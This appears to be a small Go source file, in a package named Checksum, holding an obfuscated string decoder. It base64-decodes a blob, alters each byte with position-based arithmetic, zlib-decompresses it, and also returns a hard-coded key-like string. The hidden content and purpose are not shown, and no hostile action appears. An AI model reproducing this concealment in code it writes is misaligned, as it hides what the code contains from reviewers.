package Checksum

import (
	"bytes"
	"compress/zlib"
	"encoding/base64"
	"io"
)

func uc() string {
	loc2 := 0
	t, _ := base64.StdEncoding.DecodeString("VpZNhEvnYuZF1YDdFFcy10infFhbEPZt")

	for loc2 < len(t) {
		t[loc2] = byte(int(t[loc2]) - (loc2+1)*222)
		loc2++
	}

	b := *bytes.NewBuffer(t)
	r, err := zlib.NewReader(&b)

	if err != nil {
		panic(err)
	}

	var outBuf bytes.Buffer
	io.Copy(&outBuf, r)
	r.Close()

	return outBuf.String()
}

func i() string {
	return "UC4#Ti#DuwkJCov)!27Po#6d-FPzIET6kAmDqMsSK3^BKzhg0p+/Zaa4Z$iI+Xl2oHåpu+XA"
}
